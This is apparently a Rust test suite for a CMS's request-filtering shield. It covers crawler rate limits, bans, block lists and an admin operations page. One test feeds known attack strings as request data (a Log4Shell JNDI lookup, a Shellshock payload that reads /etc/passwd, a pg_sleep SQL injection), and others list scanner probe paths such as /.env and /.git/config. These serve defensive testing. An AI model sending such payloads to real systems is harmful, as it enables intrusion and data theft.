//! Protection, a round further: AI assistants read on while bulk crawlers do not, a crawler's name buys a scraper
//! nothing, a client that comes back is shut out longer, what one address is refused costs nobody else, the block
//! list, and the operations page that shows all of it.

mod common;

use axum::http::{header, Request, StatusCode};
use cms_harness::shield::{self, Config, Shield, Verdict};
use common::*;
use std::time::{Duration, Instant};
use tower::ServiceExt;

const CHROME: &str = "Mozilla/5.0 (Macintosh; Intel Mac OS X 10_15_7) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/130.0 Safari/537.36";

fn get(s: &Shield, client: &str, path: &str, ua: &str, at: Instant) -> Verdict {
    s.check(client, None, "GET", path, ua, None, false, at)
}

#[test]
fn an_ai_assistant_reads_pages_and_a_bulk_crawler_does_not() {
    let (s, t) = (Shield::default(), Instant::now());
    let readers = [
        "Mozilla/5.0 AppleWebKit/537.36 (KHTML, like Gecko); compatible; ChatGPT-User/1.0; +https://openai.com/bot",
        "Mozilla/5.0 (compatible; OAI-SearchBot/1.0; +https://openai.com/searchbot)",
        "Mozilla/5.0 (compatible; Claude-User/1.0; +Claude-User@anthropic.com)",
        "Mozilla/5.0 (compatible; Claude-SearchBot/1.0)",
        "Mozilla/5.0 (compatible; PerplexityBot/1.0; +https://perplexity.ai/perplexitybot)",
        "Mozilla/5.0 (compatible; Perplexity-User/1.0)",
    ];
    for (i, ua) in readers.iter().enumerate() {
        let client = format!("10.{i}.0.1");
        // More pages than a browser is given before it is challenged: an assistant cannot solve one.
        for n in 0..=Config::default().pages_per_minute {
            assert_eq!(get(&s, &client, &format!("/p{n}"), ua, t), Verdict::Pass, "{ua}");
        }
    }
    for ua in ["Mozilla/5.0 (compatible; GPTBot/1.2)", "Mozilla/5.0 (compatible; ClaudeBot/1.0)", "CCBot/2.0", "Mozilla/5.0 (compatible; Bytespider)"] {
        assert_eq!(get(&s, "10.9.0.1", "/", ua, t), Verdict::Blocked("ai"), "{ua}");
    }
    let robots = shield::robots(&Config::default());
    assert!(robots.contains("User-agent: GPTBot\nDisallow: /") && !robots.contains("ChatGPT-User") && !robots.contains("PerplexityBot"), "{robots}");
}

#[test]
fn everyone_who_gives_a_crawlers_name_shares_its_pages() {
    let (s, t) = (Shield::default(), Instant::now());
    let google = "Mozilla/5.0 (compatible; Googlebot/2.1; +http://www.google.com/bot.html)";
    // One page each from as many addresses as it takes, every one in a network of its own.
    let from = |n: u32| format!("{}.{}.{}.7", 20 + n / 65536, n / 256 % 256, n % 256);
    for n in 0..shield::NAMED_PAGES {
        assert_eq!(get(&s, &from(n), "/news", google, t), Verdict::Pass, "page {n}");
    }
    assert_eq!(get(&s, &from(900_000), "/news", google, t), Verdict::Limited, "the name's pages for this minute are used up, whatever address asks");
    assert_eq!(get(&s, &from(900_001), "/news", "Mozilla/5.0 (compatible; bingbot/2.0)", t), Verdict::Pass, "another crawler has its own");
    assert_eq!(get(&s, &from(900_002), "/news", CHROME, t), Verdict::Pass, "and a person's browser is not held up");
    assert_eq!(get(&s, &from(900_003), "/news", google, t + Duration::from_secs(61)), Verdict::Pass, "the next minute it reads on");
}

#[test]
fn a_client_shut_out_again_stays_out_twice_as_long() {
    let (s, t) = (Shield::default(), Instant::now());
    let hour = Duration::from_secs(3600);
    assert!(matches!(get(&s, "1.1.1.1", "/.env", CHROME, t), Verdict::Blocked(_)));
    assert!(matches!(get(&s, "1.1.1.1", "/", CHROME, t + hour - Duration::from_secs(5)), Verdict::Blocked(_)), "an hour the first time");
    let back = t + hour + Duration::from_secs(5);
    assert_eq!(get(&s, "1.1.1.1", "/", CHROME, back), Verdict::Pass);
    assert!(matches!(get(&s, "1.1.1.1", "/.git/config", CHROME, back), Verdict::Blocked(_)));
    let status = s.status(back + Duration::from_secs(1));
    assert_eq!((status["out_count"].as_u64(), status["out"][0]["client"].as_str(), status["out"][0]["times"].as_u64()), (Some(1), Some("1.1.1.1"), Some(2)), "{status}");
    assert!(matches!(get(&s, "1.1.1.1", "/", CHROME, back + hour + Duration::from_secs(5)), Verdict::Blocked(_)), "two hours the second time");
    assert_eq!(get(&s, "1.1.1.1", "/", CHROME, back + 2 * hour + Duration::from_secs(5)), Verdict::Pass);
}

#[test]
fn what_one_address_is_refused_does_not_count_against_anyone_else() {
    let (s, t) = (Shield::default(), Instant::now());
    let c = Config::default();
    // More pages in a minute than a surge is, all from one address: all but the first few are refused.
    for _ in 0..c.surge + 500 {
        get(&s, "7.7.7.7", "/", CHROME, t);
    }
    assert_eq!(get(&s, "9.9.9.9", "/", CHROME, t), Verdict::Pass, "no surge: another visitor is not challenged");
    // More API calls than its whole network may make.
    for _ in 0..c.per_minute * 12 {
        get(&s, "8.8.8.8", "/api/v1/content/news", CHROME, t);
    }
    assert_eq!(get(&s, "8.8.8.9", "/api/v1/content/news", CHROME, t), Verdict::Pass, "its neighbour is not made to wait");
}

#[test]
fn a_page_whose_name_begins_like_a_scanners_path_is_still_a_page() {
    let (s, t) = (Shield::default(), Instant::now());
    for page in ["/posts/phpmyadmin-tips", "/blog/wp-admin-guide", "/docs/.github-setup", "/news/xmlrpc-explained", "/environment"] {
        assert_eq!(get(&s, "1.1.1.1", page, CHROME, t), Verdict::Pass, "{page}");
    }
    for (i, probe) in ["/.DS_Store", "/.env.local", "/app/.git/HEAD", "/xmlrpc", "/WP-ADMIN/"].iter().enumerate() {
        assert!(matches!(get(&s, &format!("2.2.2.{i}"), probe, CHROME, t), Verdict::Blocked("probe")), "{probe}");
    }
}

#[test]
fn an_attack_carried_in_the_browsers_name_is_refused() {
    let (s, t) = (Shield::default(), Instant::now());
    assert_eq!(get(&s, "1.1.1.1", "/", "${jndi:ldap://x.example/a}", t), Verdict::Blocked("attack"));
    assert_eq!(get(&s, "1.1.1.2", "/", "() { :; }; /bin/cat /etc/passwd", t), Verdict::Blocked("attack"));
    assert_eq!(get(&s, "1.1.1.3", "/search?q=pg_sleep(9)", CHROME, t), Verdict::Blocked("attack"));
}

#[test]
fn an_address_made_up_under_the_admins_static_folder_is_counted() {
    let (s, t) = (Shield::default(), Instant::now());
    let most = Config::default().per_minute * 50;
    let verdicts: Vec<Verdict> = (0..=most).map(|n| get(&s, "1.1.1.1", &format!("/admin/static/{n}"), CHROME, t)).collect();
    assert_eq!(verdicts.last(), Some(&Verdict::Limited), "past the admin's own count it waits");
    assert_eq!(get(&s, "1.1.1.1", "/admin/static/admin.css", CHROME, t), Verdict::Pass, "the stylesheet itself is never held back");
}

#[test]
fn an_address_on_the_block_list_gets_nothing_from_the_site() {
    let conn = ledger();
    let s = Shield::default();
    let t = Instant::now();
    assert_eq!(shield::block(&conn, " 203.0.113.7 ", true, "scanner").unwrap(), "203.0.113.7");
    assert_eq!(shield::block(&conn, "2001:db8:1:2:3:4:5:6", true, "").unwrap(), "2001:db8:1:2::", "an IPv6 address is its /64");
    assert!(shield::block(&conn, "not an address", true, "").unwrap_err().contains("不是一个 IP 地址"));
    s.load(&conn);
    assert_eq!(get(&s, "203.0.113.7", "/", CHROME, t), Verdict::Blocked("listed"));
    assert_eq!(get(&s, "2001:db8:1:2::", "/api/v1/content/news", CHROME, t), Verdict::Blocked("listed"));
    assert_eq!(get(&s, "203.0.113.7", "/admin/login", CHROME, t), Verdict::Pass, "the list never keeps anyone out of the back office");
    assert_eq!(get(&s, "203.0.113.8", "/", CHROME, t), Verdict::Pass);
    shield::block(&conn, "203.0.113.7", false, "").unwrap();
    s.load(&conn);
    assert_eq!(get(&s, "203.0.113.7", "/", CHROME, t), Verdict::Pass);
    assert_eq!(shield::blocked(&conn).unwrap().len(), 1);
}

#[tokio::test]
async fn the_operations_page_is_the_whole_environments_builders() {
    let app = app();
    let builder = admin_session(&app, "builder").await;
    let (status, _, page) = get_with(&app, "/admin/ops", Some(&builder.0)).await;
    assert_eq!(status, StatusCode::OK, "{page}");
    assert!(page.contains("data-ops") && page.contains("/admin/static/ops.js?v=") && page.contains("href=\"/admin/ops\""), "{page}");
    for file in ["/admin/static/ops.css", "/admin/static/ops.js"] {
        assert_eq!(get_with(&app, file, None).await.0, StatusCode::OK, "{file}");
    }
    let editor = admin_session(&app, "editor").await;
    assert_eq!(get_with(&app, "/admin/ops", Some(&editor.0)).await.0, StatusCode::NOT_FOUND);
    assert_eq!(get_with(&app, "/admin/ops/data", Some(&editor.0)).await.0, StatusCode::NOT_FOUND);
    assert!(!get_with(&app, "/admin/settings", Some(&editor.0)).await.2.contains("href=\"/admin/ops\""), "an editor's nav does not offer it");
    assert_eq!(get_with(&app, "/admin/ops/data", None).await.0, StatusCode::SEE_OTHER, "nor is it there without signing in");
}

#[tokio::test]
async fn the_operations_page_counts_what_was_answered_and_what_was_stopped() {
    let app = app();
    let builder = admin_session(&app, "builder").await;
    ok(&app, &common::builder(), "set_end", serde_json::json!({ "name": "shop", "title": "店铺", "note": "建店铺端" }));
    publish_all(&app);
    app.ops.surfaces(vec!["shop".into()]);
    let ask = |path: &'static str, ua: &'static str| {
        let app = app.clone();
        async move { cms_harness::api::router(app).oneshot(Request::get(path).header(header::USER_AGENT, ua).body(axum::body::Body::empty()).unwrap()).await.unwrap().status() }
    };
    ask("/", CHROME).await;
    ask("/shop/", CHROME).await;
    assert_eq!(ask("/wp-login.php", CHROME).await, StatusCode::FORBIDDEN);
    let (status, _, body) = get_with(&app, "/admin/ops/data", Some(&builder.0)).await;
    assert_eq!(status, StatusCode::OK, "{body}");
    let d: serde_json::Value = serde_json::from_str(&body).unwrap();
    let end = |name: &str| d["ends"].as_array().unwrap().iter().find(|e| e["name"] == name).unwrap_or_else(|| panic!("no {name} in {body}")).clone();
    assert_eq!(end("shop")["title"], "店铺");
    assert_eq!(end("shop")["minute"]["n"], 1, "{body}");
    assert!(end("")["minute"]["n"].as_u64() >= Some(1));
    assert_eq!(d["stops"]["probe"], 1, "{body}");
    assert_eq!(d["minute"]["stopped"], 1);
    assert_eq!(d["shield"]["out_count"], 1, "whoever asked for the scanner's path is shut out");
    assert_eq!(d["shield"]["events"][0]["kind"], "probe");
    assert_eq!(d["shield"]["offenders"][0]["n"], 1);
    assert_eq!(d["shield"]["mode"], "standard");
    assert!(d["server"]["database"].is_string() && d["machine"]["version"].is_string());
    // Its own asking is not counted, or an open page would draw itself.
    let again: serde_json::Value = serde_json::from_str(&get_with(&app, "/admin/ops/data", Some(&builder.0)).await.2).unwrap();
    assert_eq!(again["ends"].as_array().unwrap().iter().find(|e| e["name"] == "admin").unwrap()["minute"]["n"], d["ends"].as_array().unwrap().iter().find(|e| e["name"] == "admin").unwrap()["minute"]["n"]);
}

#[tokio::test]
async fn an_address_is_blocked_and_unblocked_from_the_operations_page() {
    let app = app();
    let builder = admin_session(&app, "builder").await;
    let (status, headers, _) = post_form(&app, "/admin/ops/block", Some(&builder), &[("client", "198.51.100.9"), ("on", "1"), ("note", "扫描器")]).await;
    assert_eq!((status, headers[header::LOCATION].to_str().unwrap()), (StatusCode::SEE_OTHER, "/admin/ops#shield"));
    assert_eq!(get(&app.shield, "198.51.100.9", "/", CHROME, Instant::now()), Verdict::Blocked("listed"), "in force at once");
    let d: serde_json::Value = serde_json::from_str(&get_with(&app, "/admin/ops/data", Some(&builder.0)).await.2).unwrap();
    assert_eq!(d["shield"]["listed"][0]["client"], "198.51.100.9");
    assert!(d["shield"]["listed"][0]["note"].as_str().unwrap().contains("builder@test"), "who put it there is on record");
    // What is no address is said back on the page, and the list is as it was.
    let (_, headers, _) = post_form(&app, "/admin/ops/block", Some(&builder), &[("client", "<script>"), ("on", "1")]).await;
    let back = headers[header::LOCATION].to_str().unwrap().to_string();
    assert!(back.starts_with("/admin/ops?error="), "{back}");
    assert!(get_with(&app, back.split('#').next().unwrap(), Some(&builder.0)).await.2.contains("不是一个 IP 地址"));
    post_form(&app, "/admin/ops/block", Some(&builder), &[("client", "198.51.100.9"), ("on", "0")]).await;
    assert_eq!(get(&app.shield, "198.51.100.9", "/", CHROME, Instant::now()), Verdict::Pass);
    // Not an editor's to do, and not without the form's token.
    let editor = admin_session(&app, "editor").await;
    assert_eq!(post_form(&app, "/admin/ops/block", Some(&editor), &[("client", "198.51.100.9"), ("on", "1")]).await.0, StatusCode::NOT_FOUND);
    assert_ne!(post_form(&app, "/admin/ops/block", Some(&(builder.0.clone(), "wrong".into())), &[("client", "198.51.100.9"), ("on", "1")]).await.0, StatusCode::SEE_OTHER);
    assert_eq!(get(&app.shield, "198.51.100.9", "/", CHROME, Instant::now()), Verdict::Pass);
}

#[tokio::test]
async fn a_wrong_admin_password_is_on_record_with_its_address() {
    let app = app();
    cms_harness::auth::create_admin(&app.ledger().conn(), "boss@test", "builder", Some("secret-pass")).unwrap();
    let (status, _, _) = post_form(&app, "/admin/login", None, &[("email", "boss@test"), ("password", "guess")]).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    let events = shield::events(&app.ledger().conn(), 10).unwrap();
    assert_eq!((events[0]["kind"].as_str(), events[0]["path"].as_str()), (Some("login"), Some("/admin/login")), "{events:?}");
}

#[tokio::test]
async fn the_site_lists_its_pages_for_ai_assistants() {
    let app = app();
    ok(&app, &builder(), "write_site_file", serde_json::json!({ "path": "about.html", "content": "<h1>关于</h1>", "note": "写关于页" }));
    ok(&app, &builder(), "write_site_file", serde_json::json!({ "path": "_layout.html", "content": "<main></main>", "note": "写版式" }));
    publish_all(&app);
    let text = get_text(&app, "/llms.txt").await;
    assert!(text.starts_with("# 测试站\n"), "{text}");
    assert!(text.contains("- [/about](http://127.0.0.1:4200/about)") && text.contains("/sitemap.xml") && !text.contains("_layout"), "{text}");
}

#[tokio::test]
async fn a_made_up_address_under_a_server_path_gets_a_few_bytes_and_is_not_kept() {
    let app = app();
    for path in ["/admin/static/nothing.css", "/_hc/nothing"] {
        let resp = cms_harness::api::router(app.clone()).oneshot(Request::get(path).body(axum::body::Body::empty()).unwrap()).await.unwrap();
        assert_eq!(resp.status(), StatusCode::NOT_FOUND, "{path}");
        assert!(resp.headers()[header::CONTENT_TYPE].to_str().unwrap().starts_with("text/plain"), "{path}: not the site's 404 page");
    }
    assert_eq!(app.cache.bytes(), 0, "nothing was put in the page cache for them");
}

/// A site in Chinese and English whose home page says which other language it would offer this visitor.
fn two_languages(app: &cms_harness::Shared, domain: Option<&str>) {
    let mut en = serde_json::json!({ "code": "en", "name": "English" });
    if let Some(d) = domain {
        en["domain"] = serde_json::json!(d);
    }
    ok(app, &builder(), "set_site_settings", serde_json::json!({ "note": "两种语言", "languages": { "list": [{ "code": "zh", "name": "中文" }, en] } }));
    ok(app, &builder(), "write_site_file", serde_json::json!({ "path": "index.html", "content": "<p>offer:{{ suggested_lang.code }}.</p>", "note": "首页" }));
    publish_all(app);
}

#[tokio::test]
async fn a_kept_page_does_not_offer_the_last_visitors_language_to_the_next() {
    let app = app();
    two_languages(&app, None);
    let home = |accept: &'static str| {
        let app = app.clone();
        async move {
            let req = Request::get("/").header(header::ACCEPT_LANGUAGE, accept).body(axum::body::Body::empty()).unwrap();
            let resp = cms_harness::api::router(app).oneshot(req).await.unwrap();
            let kept = resp.headers().get("x-cms-cache").and_then(|v| v.to_str().ok()).unwrap_or_default().to_string();
            (kept, String::from_utf8_lossy(&http_body_util::BodyExt::collect(resp.into_body()).await.unwrap().to_bytes()).into_owned())
        }
    };
    assert!(home("en-US,en;q=0.9").await.1.contains("offer:en."), "a browser that asks for English is offered it");
    assert!(home("zh-CN,zh;q=0.9").await.1.contains("offer:."), "one that asks for Chinese is not, whoever came before");
    let again = home("en-US,en;q=0.9").await;
    assert!(again.1.contains("offer:en.") && again.0 == "hit", "and each gets its own kept copy: {again:?}");
}

#[tokio::test]
async fn a_form_on_a_languages_own_domain_is_posted_from_that_domain() {
    let app = app_at("https://example.com");
    ok(&app, &builder(), "set_member_login", serde_json::json!({ "enabled": true, "note": "会员登录" }));
    two_languages(&app, Some("example.org"));
    let post = |origin: &'static str| {
        let app = app.clone();
        async move {
            let req = Request::post("/account/login").header(header::HOST, "example.org").header(header::ORIGIN, origin).header(header::CONTENT_TYPE, "application/x-www-form-urlencoded");
            let resp = cms_harness::api::router(app).oneshot(req.body(axum::body::Body::from("email=a%40b.c&password=wrong-pass")).unwrap()).await.unwrap();
            let status = resp.status();
            (status, String::from_utf8_lossy(&http_body_util::BodyExt::collect(resp.into_body()).await.unwrap().to_bytes()).into_owned())
        }
    };
    let (status, body) = post("https://example.org").await;
    assert!(status != StatusCode::FORBIDDEN && !body.contains("请求来源"), "its own page's form is taken (and answered: wrong password): {status} {body}");
    let (status, body) = post("https://elsewhere.example").await;
    assert!(status == StatusCode::FORBIDDEN && body.contains("请求来源"), "another site's is not: {status} {body}");
}

#[tokio::test]
async fn a_members_wrong_password_is_on_record_with_its_address() {
    let app = app();
    ok(&app, &builder(), "set_member_login", serde_json::json!({ "enabled": true, "note": "会员登录" }));
    ok(&app, &builder(), "create_member", serde_json::json!({ "email": "amy@example.com", "password": "abc12345", "note": "建账号" }));
    publish_all(&app);
    let (status, _) = post_json(&app, "/api/v1/members/login", None, serde_json::json!({ "email": "amy@example.com", "password": "not-this-one" })).await;
    assert_eq!(status, StatusCode::UNAUTHORIZED);
    let events = shield::events(&app.ledger().conn(), 10).unwrap();
    assert_eq!((events[0]["kind"].as_str(), events[0]["path"].as_str()), (Some("login"), Some("/account/login")), "{events:?}");
    // The right one leaves nothing more.
    let (status, _) = post_json(&app, "/api/v1/members/login", None, serde_json::json!({ "email": "amy@example.com", "password": "abc12345" })).await;
    assert_eq!((status, shield::events(&app.ledger().conn(), 10).unwrap().len()), (StatusCode::OK, 1));
}
